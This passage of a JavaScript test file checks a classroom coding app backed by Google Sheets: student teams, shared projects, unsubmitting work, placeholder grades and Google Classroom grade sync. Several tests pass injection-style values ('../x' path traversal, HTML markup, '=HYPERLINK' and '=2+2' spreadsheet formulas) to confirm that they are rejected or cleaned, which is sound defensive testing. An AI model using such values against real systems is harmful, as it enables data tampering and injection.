  assert.deepEqual(bea('answerCrew', true), { joined: true });
  assert.equal(crewOf('Ari M').lesson_id, 't3');
  assert.equal(crewOf('Ari M').id, crewOf('Bea T').id);
  assert.equal(bea('myCrew').crew_id, crewOf('Bea T').id);
  // None of this waits for the save lock: a whole class answering the offer once made saves say
  // "busy". With the lock held by someone else, teams still work, and they cost few Sheet calls.
  server.fail.busyLock = true;
  const reads = () => [...server.sheets.values()].reduce((n, sh) => n + sh.reads, 0);
  let before = reads();
  dee('askCrew', 't5', all['Cam R']);
  assert.ok(reads() - before <= 6, `asking took ${reads() - before} reads`);
  before = reads();
  cam('answerCrew', true);
  assert.ok(reads() - before <= 9, `saying yes took ${reads() - before} reads`);
  assert.equal(crewOf('Dee L').id, crewOf('Cam R').id);
  assert.equal(dee('myCrew').crew_id, crewOf('Dee L').id);
  // A team carries on to the next lesson: the same team, and the lessons it has been on are kept,
  // so its points are not lost. Only the student's own row moves, and it needs no lock.
  const teamId = crewOf('Dee L').id;
  assert.deepEqual(dee('keepCrew', 't6'), { kept: true });
  assert.equal(crewOf('Dee L').id, teamId);
  assert.equal(crewOf('Dee L').lesson_id, 't6');
  assert.deepEqual(crewOf('Dee L').lessons, ['t5', 't6']);
  assert.equal(crewOf('Cam R').lesson_id, 't5', 'a teammate still on the old lesson is not moved');
  assert.equal(dee('myCrew').lesson_id, 't6');
  denied(() => dee('keepCrew', '../x'));
  dee('nameCrew', 'Quick Ones', 'b2-1-3');
  dee('leaveCrew');
  assert.equal(crewOf('Cam R'), null);
  denied(() => dee('saveWork', 't5', { code: 'x', assets: {} }));
  server.fail.busyLock = false;
  // Asking someone who asked you is a yes. A third joins the team that is there.
  cam('askCrew', 't3', ids[ARI]);
  assert.deepEqual(ari('askCrew', 't3', all['Cam R']), { joined: true });
  assert.equal(crewOf('Cam R').id, crewOf('Ari M').id);
  // A fourth cannot get in, whoever asks.
  dee('askCrew', 't3', ids[BEA]);
  denied(() => bea('answerCrew', true));
  assert.equal(crewOf('Dee L'), null);
  // A name and banner belong to the whole team; a stranger's markup does not get through.
  denied(() => dee('nameCrew', 'Loners', 'b1-1-1'));
  assert.deepEqual(bea('nameCrew', '  <b>Fire</b>   Foxes!!  =2+2', 'b3-1-12'), { name: 'bFireb Foxes!! 22', banner: 'b3-1-12' });
  assert.deepEqual(bea('nameCrew', 'Fire Foxes', '=HYPERLINK'), { name: 'Fire Foxes', banner: '' });
  bea('nameCrew', 'Fire Foxes', 'b3-1-12');
  assert.equal(crewOf('Cam R').name, 'Fire Foxes');
  assert.equal(crewOf('Ari M').banner, 'b3-1-12');
  // Leaving a team of three leaves a pair; leaving a pair ends the team for both.
  cam('leaveCrew');
  assert.equal(crewOf('Cam R'), null);
  assert.equal(crewOf('Ari M').id, crewOf('Bea T').id);
  // The teacher: only their own class; rename, take one out, break up, and switch teams off.
  denied(() => other('crewAdmin', cls.id, { action: 'all' }));
  denied(() => ari('crewAdmin', cls.id, { action: 'all' }));
  denied(() => teacher('crewAdmin', clsB.id, { action: 'all' }));
  teacher('crewAdmin', cls.id, { action: 'rename', crew_id: crewOf('Ari M').id, name: '' });
  assert.equal(crewOf('Bea T').name, '');
  dee('askCrew', 't3', ids[ARI]);
  ari('answerCrew', true);
  teacher('crewAdmin', cls.id, { action: 'remove', student_id: all['Dee L'] });
  assert.equal(crewOf('Dee L'), null);
  assert.ok(crewOf('Ari M'));
  teacher('crewAdmin', cls.id, { action: 'break', crew_id: crewOf('Ari M').id });
  assert.equal(crewOf('Ari M'), null);
  assert.equal(ari('myCrew').crew_id, '');
  denied(() => other('setTeamsOpen', cls.id, false));
  teacher('setTeamsOpen', cls.id, false);
  denied(() => ari('askCrew', 't3', ids[BEA]));
  assert.equal(ari('session').class.teams, 'off');
  teacher('setTeamsOpen', cls.id, true);
  // A team for another lesson replaces the old one.
  ari('askCrew', 't3', ids[BEA]); bea('answerCrew', true);
  ari('askCrew', 't4', all['Dee L']); dee('answerCrew', true);
  assert.equal(crewOf('Ari M').lesson_id, 't4');
  assert.equal(crewOf('Bea T'), null, 'the partner left alone is let go');
});

test('a team can choose to share one project: everyone agrees first, and leaving takes a student back out', () => {
  const { server, teacher, ari, bea, cls, ids } = setup();
  teacher('addStudents', cls.id, ['Cam R, cam@school.test']);
  const all = Object.fromEntries(teacher('listStudents', cls.id).map((s) => [s.display_name, s.id]));
  const cam = server.as('cam@school.test');
  const prev = {};
  denied(() => ari('shareCrew', ids[ARI]));
  // Only a project, and only someone on the team can be the one whose game it starts from.
  ari('askCrew', 't3', ids[BEA]); bea('answerCrew', true);
  denied(() => ari('shareCrew', ids[ARI]));
  ari('askCrew', 'c6', ids[BEA]); bea('answerCrew', true);
  cam('askCrew', 'c6', ids[ARI]); ari('answerCrew', true);
  denied(() => ari('shareCrew', 'someone-else'));
  // One yes is an offer, not a shared project.
  assert.deepEqual(ari('shareCrew', ids[ARI]), { shared: false, waiting: 2 });
  assert.equal(ari('teamFor', 'c6', prev, {}), null);
  assert.deepEqual(bea('myCrew').share, { lead: ids[ARI], agreed: [ids[ARI]] });
  assert.deepEqual(bea('shareCrew', ids[ARI]), { shared: false, waiting: 1 });
  // A no clears the offer for everyone.
  assert.deepEqual(cam('shareCrew', ''), { shared: false });
  assert.equal(ari('myCrew').share, null);
  assert.equal(bea('teamFor', 'c6', prev, {}), null);
  // Everyone says yes: it is a group like one the teacher makes, led by the game it starts from.
  ari('shareCrew', ids[BEA]); bea('shareCrew', ids[BEA]);
  assert.deepEqual(cam('shareCrew', ids[BEA]), { shared: true });
  const team = ari('teamFor', 'c6', prev, {});
  assert.deepEqual(team.members.map((m) => m.id), [ids[BEA], ids[ARI], all['Cam R']]);
  assert.equal(team.made_by, 'students');
  assert.equal(cam('myCrew').shared, true);
  assert.equal(teacher('listTeams', cls.id).length, 1);
  denied(() => ari('shareCrew', ids[ARI]));
  // Leaving the team leaves the shared project; when two are left and one goes, it ends.
  cam('leaveCrew');
  assert.equal(cam('teamFor', 'c6', prev, {}), null);
  assert.equal(ari('teamFor', 'c6', prev, {}).members.length, 2);
  teacher('crewAdmin', cls.id, { action: 'remove', student_id: ids[ARI] });
  assert.equal(bea('teamFor', 'c6', prev, {}), null);
  assert.equal(teacher('listTeams', cls.id).length, 0);
  // A group the teacher made is never undone by a student leaving a team.
  teacher('saveTeams', cls.id, 'c6', [[ids[ARI], ids[BEA]]]);
  ari('askCrew', 'c6', all['Cam R']); cam('answerCrew', true);
  denied(() => ari('shareCrew', ids[ARI]));
  ari('leaveCrew');
  assert.equal(ari('teamFor', 'c6', prev, {}).members.length, 2);
});

test('a student can take back work they handed in, and only their own', () => {
  const { teacher, ari, bea, cls, beaWork } = setup();
  const statusOf = (who, lesson) => who('myWorks', [lesson]).find((w) => w.lesson_id === lesson);
  denied(() => ari('unsubmitWork', 't1'));          // only saved, never handed in
  denied(() => teacher('unsubmitWork', 't1'));
  denied(() => ari('unsubmitWork', '../x'));
  ari('submitWork', 't1', { code: 'ARI CODE', assets: {}, reflection: 'I drew a sun.', auto_ok: true, checks_passed: 5 });
  assert.equal(teacher('waitingWork').length, 1);
  assert.deepEqual(ari('unsubmitWork', 't1'), { lesson_id: 't1', status: 'in_progress' });
  const mine = statusOf(ari, 't1');
  assert.equal(mine.status, 'in_progress');
  assert.equal(mine.code, 'ARI CODE', 'the code and the reflection are kept');
  assert.equal(mine.reflection, 'I drew a sun.');
  assert.equal(teacher('waitingWork').length, 0, 'it leaves the teacher\'s list');
  assert.equal(teacher('classBoard', cls.id).find((s) => s.display_name === 'Ari M').works.find((w) => w.lesson_id === 't1').status, 'in_progress');
  denied(() => ari('unsubmitWork', 't1'));
  // Approved work can be taken back to improve it. The grade stays until the teacher looks again,
  // and after that the student can save and hand it in once more.
  assert.equal(statusOf(bea, 't1').status, 'approved');
  denied(() => bea('saveWork', 't1', { code: 'BEA BETTER', assets: {} }));
  bea('unsubmitWork', 't1');
  assert.equal(statusOf(bea, 't1').status, 'in_progress');
  assert.equal(statusOf(bea, 't1').grade.feedback, 'PRIVATE FEEDBACK');
  bea('saveWork', 't1', { code: 'BEA BETTER', assets: {} });
  const back = bea('submitWork', 't1', { code: 'BEA BEST', assets: {}, reflection: 'Better now.', auto_ok: true });
  assert.equal(back.id, beaWork.id);
  assert.equal(teacher('waitingWork').length, 1, 'the teacher sees it again');
  // Work sent back is already the student's to change.
  const again = ari('submitWork', 't1', { code: 'ARI CODE 2', assets: {}, reflection: 'x', auto_ok: true });
  teacher('saveGrade', again.id, { scores: {}, total: 0, max_total: 12, feedback: 'Fix the sun.', status: 'returned' });
  denied(() => ari('unsubmitWork', 't1'));
});

test('a past-due placeholder fills only an empty grade, and the real grade replaces it later', () => {
  const data = classroomData();
  const server = createServer({ owner: OWNER, classroom: data });
  const t = server.as(OWNER);
  t('listClasses');
  server.sheets.get('Teachers').appendRow([OTHER, 'Other', '2026-01-01']);
  const [r] = t('importCourses', ['c1']);
  const cid = r.class_id;
  const ava = server.as('ava@school.test');
  const ben = server.as('ben@school.test');
  const L1 = { key: 'L1', ids: ['t1'] };
  const L2 = { key: 'L2', ids: ['t3'] };
  t('createAssignments', cid, [{ ...L1, title: 'Hello, Canvas', points: 12, due: '2020-01-15' }, { ...L2, title: 'It Moves!', points: 12, due: '2099-01-15' }], { publish: true });
  data.madeSubs = { c1: [{ id: 'subA', userId: 'g1', courseWorkId: 'made-1' }, { id: 'subB', userId: 'g2', courseWorkId: 'made-1' }, { id: 'subC', userId: 'g3', courseWorkId: 'made-1' }] };
  const ids = Object.fromEntries(t('listStudents', cid).map((s) => [s.display_name, s.id]));
  // Ava handed it in, so only Ben and Cy are past due. The lesson due in 2099 is not counted.
  ava('submitWork', 't1', { code: 'x', assets: {}, auto_ok: true });
  ben('saveWork', 't1', { code: 'x', assets: {} });
  denied(() => ava('placeholderList', cid, [L1]));
  denied(() => server.as(OTHER)('sendPlaceholders', cid, [L1], [ids['Ben T']], {}));
  const list = t('placeholderList', cid, [L1, L2]);
  assert.deepEqual(list.students.map((s) => s.display_name), ['Ben T', 'Cy', 'No E'].filter((n) => ids[n]));
  assert.deepEqual(list.students[0].lessons, [{ key: 'L1', title: 'Hello, Canvas', due: '2020-01-15', value: 6, points: 12 }]);
  // Only the students the teacher ticked, and nothing is returned unless asked.
  const first = t('sendPlaceholders', cid, [L1, L2], [ids['Ben T']], { percent: 50 });
  assert.deepEqual([first.sent, first.returned], [1, 0]);
  assert.deepEqual(data.patched[0], { courseId: 'c1', workId: 'made-1', subId: 'subB', draftGrade: 6, assignedGrade: 6 });
  assert.equal((data.returnedSubs || []).length, 0);
  // A second press does not send it again; Cy, returned this time, is told.
  assert.deepEqual(t('placeholderList', cid, [L1]).students.map((s) => s.display_name).includes('Ben T'), false);
  const second = t('sendPlaceholders', cid, [L1], [ids['Ben T'], ids.Cy], { percent: 50, giveBack: true });
  assert.deepEqual([second.sent, second.returned], [1, 1]);
  assert.equal(data.returnedSubs[0].subId, 'subC');
  // Classroom sometimes refuses to return work ("Precondition check failed"). The grade is still
  // set, and the refusals come back as one line for the assignment, not one alarm a student.
  data.refuseReturn = true;
  const third = t('sendPlaceholders', cid, [L2], [ids['Ben T'], ids.Cy], { percent: 50, giveBack: true });
  data.refuseReturn = false;
  if (third.sent) {
    assert.equal(third.returned, 0);
    assert.equal(third.failed.length, 1);
    assert.match(third.failed[0], /the grade is in Classroom/);
    assert.equal(third.unreturned, third.sent);
  }
  // Ben hands it in and it is approved: the ordinary send replaces the placeholder and returns it.
  const w = ben('submitWork', 't1', { code: 'y', assets: {}, auto_ok: true });
  t('saveGrade', w.id, { scores: {}, total: 9, max_total: 12, feedback: '', status: 'approved' });
  const real = t('pushGrades', cid, [L1]);
  assert.deepEqual([real.sent, real.returned], [1, 1]);
  assert.deepEqual(data.patched.at(-1), { courseId: 'c1', workId: 'made-1', subId: 'subB', draftGrade: 9, assignedGrade: 9 });
  // Ben unsubmits approved work after the date: his real grade is never replaced by a placeholder.
  ben('unsubmitWork', 't1');
  assert.equal(t('placeholderList', cid, [L1]).students.some((s) => s.display_name === 'Ben T'), false);
  assert.equal(t('sendPlaceholders', cid, [L1], [ids['Ben T']], {}).sent, 0);
  // The assignment's Classroom page is given to its own class's students, for Mark as done.
  assert.match(ava('classLinks', cid).L1, /^https:\/\/classroom\.google\.com\//);
  denied(() => server.as(STRANGER)('classLinks', cid));
});

test('past-due tools use the due dates Google Classroom has, and say why a list is empty', () => {
  const data = classroomData();
  const server = createServer({ owner: OWNER, classroom: data });
  const t = server.as(OWNER);
  t('listClasses');
  const [r] = t('importCourses', ['c1']);
  const cid = r.class_id;
  const L1 = { key: 'L1', ids: ['t1'] };
  const L2 = { key: 'L2', ids: ['t3'] };
  // No assignments at all, then one made here with no date.
  assert.deepEqual(t('overdueList', cid, [L1]).dates, { assignments: 0, dated: 0, passed: 0, read: false });
  t('createAssignments', cid, [{ ...L1, title: 'Hello, Canvas', points: 12, due: '' }, { ...L2, title: 'It Moves!', points: 12, due: '2099-03-01' }], { publish: true });
  let list = t('overdueList', cid, [L1, L2]);
  assert.equal(list.students.length, 0);
  assert.deepEqual(list.dates, { assignments: 2, dated: 1, passed: 0, read: true });
  // The teacher sets a date in Classroom itself. It was never typed into this app.
  data.created[0].dueDate = { year: 2020, month: 1, day: 16 };
  data.created[0].dueTime = { hours: 4, minutes: 59 };
  list = t('overdueList', cid, [L1, L2]);
  assert.ok(list.students.length > 0, 'students are now past due');
  assert.equal(list.students[0].lessons[0].due, '2020-01-15', 'the date as the class sees it, not the UTC day');
  assert.deepEqual(list.dates, { assignments: 2, dated: 2, passed: 1, read: true });
  assert.equal(t('classDue', cid).L1, '2020-01-15', 'students and the class display get it too');
  assert.ok(t('placeholderList', cid, [L1]).students.length > 0);
  // A date taken off in Classroom comes off here; a failed read changes nothing.
  delete data.created[1].dueDate;
  data.listFails = true;
  assert.equal(t('overdueList', cid, [L1, L2]).dates.read, false);
  assert.equal(t('classDue', cid).L2, '2099-03-01');
  data.listFails = false;
  t('overdueList', cid, [L1, L2]);
  // With no date in Classroom, the date kept here stays: the teacher once found their dates gone.
  assert.equal(t('classDue', cid).L2, '2099-03-01');
  // Sheets can turn the saved text into a date of its own. Read back, it is still the same day,
  // on the Assignments screen and everywhere else, and the next save does not lose it.
  const tab = server.sheets.get('GradeSync');
  const dueCol = 5;
  const rowAt = tab.grid.findIndex((r, i) => i > 0 && r[1] === 'L2');
  tab.grid[rowAt][dueCol - 1] = new Date('2099-03-01T05:00:00Z'); // midnight in New York
  assert.equal(t('gradeSyncStatus', cid, [L2]).items[0].due, '2099-03-01');
  t('updateAssignments', cid, [{ ...L2, points: 20 }]);
  assert.equal(tab.grid[rowAt][dueCol - 1], '2099-03-01', 'saved again as text');
  assert.equal(t('classDue', cid).L2, '2099-03-01');
});

test('one assignment for a whole fork: the lesson grades added up, once every one is approved', () => {
  const data = classroomData();
  const server = createServer({ owner: OWNER, classroom: data });
  const t = server.as(OWNER);
  t('listClasses');
  const [r] = t('importCourses', ['c1']);
  const cid = r.class_id;
  const ava = server.as('ava@school.test');
  const ben = server.as('ben@school.test');
  const cy = server.as('cy@school.test');
  const F1 = { key: 'F1', ids: ['p1', 'p2', 'p3', 'a1', 'a2', 'a3'], sets: [['p1', 'p2', 'p3'], ['a1', 'a2', 'a3']] };
  // Only a sensible fork is taken.
  denied(() => t('gradeSyncStatus', cid, [{ key: 'F1', ids: ['p1'] }]));
  denied(() => t('gradeSyncStatus', cid, [{ key: 'F1', sets: [['../x']] }]));
  denied(() => t('gradeSyncStatus', cid, [{ key: 'X1', ids: ['p1'], sets: [['p1']] }]));
  t('createAssignments', cid, [{ ...F1, title: 'First Fork', points: 36, due: '2020-02-01' }], { publish: true });
  assert.match(data.created[0].materials[0].link.url, /stop=F1$/);
  data.madeSubs = { c1: [{ id: 'subA', userId: 'g1', courseWorkId: 'made-1' }, { id: 'subB', userId: 'g2', courseWorkId: 'made-1' }, { id: 'subC', userId: 'g3', courseWorkId: 'made-1' }] };
  const hand = (who, ids) => ids.map((id) => who('submitWork', id, { code: 'x', assets: {}, auto_ok: true }));
  const grade = (w, total) => t('saveGrade', w.id, { scores: {}, total, max_total: 12, feedback: '', status: 'approved' });
  // Ava does the platformer road, Ben the adventure road, Cy two of one road and one of the other.
  const avaWork = hand(ava, ['p1', 'p2', 'p3']);
  const benWork = hand(ben, ['a1', 'a2', 'a3']);
  const cyWork = hand(cy, ['p1', 'p2', 'a3']);
  // Handed in but not graded: nothing is sent, and nobody who handed the fork in is past due.
  assert.equal(t('gradeSyncStatus', cid, [F1]).items[0].approved, 0);
  assert.deepEqual([t('pushGrades', cid, [F1]).sent, (data.patched || []).length], [0, 0]);
  const late = t('overdueList', cid, [F1]).students.map((x) => x.display_name);
  assert.equal(late.includes('Cy'), true, 'a fork half done is not handed in');
  assert.equal(late.includes('Ben T') || late.some((n) => /^Ava/.test(n)), false);
  // Two of Ava's three graded: still nothing. All three: their sum.
  grade(avaWork[0], 12); grade(avaWork[1], 9);
  assert.equal(t('pushGrades', cid, [F1]).sent, 0, 'it waits for every lesson to be graded');
  grade(avaWork[2], 6);
  benWork.forEach((w) => grade(w, 10));
  cyWork.forEach((w) => grade(w, 12));
  const status = t('gradeSyncStatus', cid, [F1]).items[0];
  assert.deepEqual([status.approved, status.waiting], [2, 2]);
  const out = t('pushGrades', cid, [F1]);
  assert.deepEqual([out.sent, out.returned, out.checked], [2, 2, 2]);
  assert.deepEqual(data.patched.map((x) => [x.subId, x.assignedGrade]), [['subA', 27], ['subB', 30]], 'the three grades added up, whichever road; none for lessons across two roads');
  assert.equal(t('pushGrades', cid, [F1]).sent, 0);
  // A different number of points scales the sum, and a changed lesson grade changes the fork's.
  t('updateAssignments', cid, [{ ...F1, points: 100 }]);
  grade(avaWork[2], 12);
  t('pushGrades', cid, [F1]);
  assert.deepEqual(data.madeSubs.c1.map((x) => x.assignedGrade), [91.7, 83.3, undefined]);
});

test('a newer build of the app is announced to open tabs, and only a teacher can announce one', () => {
  const { server } = classroomSetup();
  const t = server.as(OWNER);
  const student = server.as('ava@school.test');
  assert.equal(t('session', 1000).build, 1000, 'the teacher opened build 1000');
  assert.equal(student('session', 1000).build, 1000);
  // A student's tab can send any number. It is never taken, or every tab would be told to reload for ever.
  assert.equal(student('session', 999999).build, 1000);
  // The teacher installs a newer build and opens the app: students on the old one hear of it.
  assert.equal(t('session', 2000).build, 2000);
  assert.equal(student('session', 1000).build, 2000);
  // An old tab of the teacher's does not take it back, and a number from the far future is refused.
  assert.equal(t('session', 1500).build, 2000);
  assert.equal(t('session', Date.now() * 10).build, 2000);
  assert.equal(typeof student('session', 1000).url, 'string');
});

test('a grade category is asked for on new assignments, and what Classroom did is reported', () => {
  const data = classroomData();
  const server = createServer({ owner: OWNER, classroom: data });
  const t = server.as(OWNER);
  t('listClasses');
  server.sheets.get('Teachers').appendRow([OTHER, 'Other', '2026-01-01']);
  const cid = t('importCourses', ['c1'])[0].class_id;
  const L1 = { key: 'L1', ids: ['t1'] }; const L2 = { key: 'L2', ids: ['t3'] };
  data.categories = [{ id: 'g1', name: 'Classwork' }, { id: 'g2', name: 'Tests' }];
  // As documented, Classroom drops a category an app sends. The assignment is still made and the count says so.
  const a = t('createAssignments', cid, [{ ...L1, title: 'One', points: 12, due: '' }], { publish: false });
  assert.equal(a.created, 1);
  assert.deepEqual(a.category, { name: 'Classwork', found: true, set: 0, ignored: 1 });
  const tried = t('setCategories', cid, 'Classwork');
  assert.equal(tried.set, 0);
  assert.equal(tried.refused, 1);
  assert.ok(tried.error);
  // If Classroom ever takes it, it is used and counted.
  data.takesCategory = true;
  const b = t('createAssignments', cid, [{ ...L2, title: 'Two', points: 12, due: '' }], { publish: false });
  assert.deepEqual(b.category, { name: 'Classwork', found: true, set: 1, ignored: 0 });
  assert.equal(t('setCategories', cid, 'classwork').set, 2);
  assert.equal(t('gradeSyncStatus', cid, [L1]).items[0].category, 'Classwork');
  // A class with no such category sets none, and only the owner may try.
  assert.equal(t('setCategories', cid, 'Homework').found, false);
  assert.equal(server.raw(OTHER, 'setCategories', [cid, 'Classwork']).ok, false);
  assert.equal(server.raw('ava@school.test', 'setCategories', [cid, 'Classwork']).ok, false);
});

test('a teacher sets one term for all their classes, and it is theirs alone', () => {
  const { server } = classroomSetup();
  const t = server.as(OWNER);
  assert.deepEqual(t('getTerm'), { from: '', to: '', missing: '50', set: false });
  assert.deepEqual(t('saveTerm', { from: '2026-12-01', to: '2027-01-22', missing: '0' }), { from: '2026-12-01', to: '2027-01-22', missing: '0', set: true });
  assert.equal(t('getTerm').to, '2027-01-22');
  // Anything that is not a date or one of the three choices is dropped.
  assert.deepEqual(t('saveTerm', { from: '<b>', to: 'tomorrow', missing: '99' }), { from: '', to: '', missing: '50', set: true });
  // Another teacher has their own, and a student has none of it.
  assert.equal(server.as(OTHER)('getTerm').set, false);
  assert.equal(server.raw('ava@school.test', 'getTerm', []).ok, false);
  assert.equal(server.raw('ava@school.test', 'saveTerm', [{ from: '2026-01-01' }]).ok, false);
});

test('a student can mark a step done themselves, and the teacher is shown which', () => {
  const { server, teacher, ids, cls } = setup();
  const ari = server.as(ARI);
  ari('saveWork', 't1', { code: 'x', assets: {}, claimed: [3, 3, 1, 99, -2, 'x'] });
  assert.deepEqual(ari('myWorks', ['t1'])[0].claimed, [1, 3]);
  // A later save that sends none keeps them; more are added.
  ari('saveWork', 't1', { code: 'y', assets: {}, claimed: [5] });
  assert.deepEqual(ari('myWorks', ['t1'])[0].claimed, [1, 3, 5]);
  assert.deepEqual(teacher('classWork', cls.id).find((w) => w.student_id === ids[ARI] && w.lesson_id === 't1').claimed, [1, 3, 5]);
});
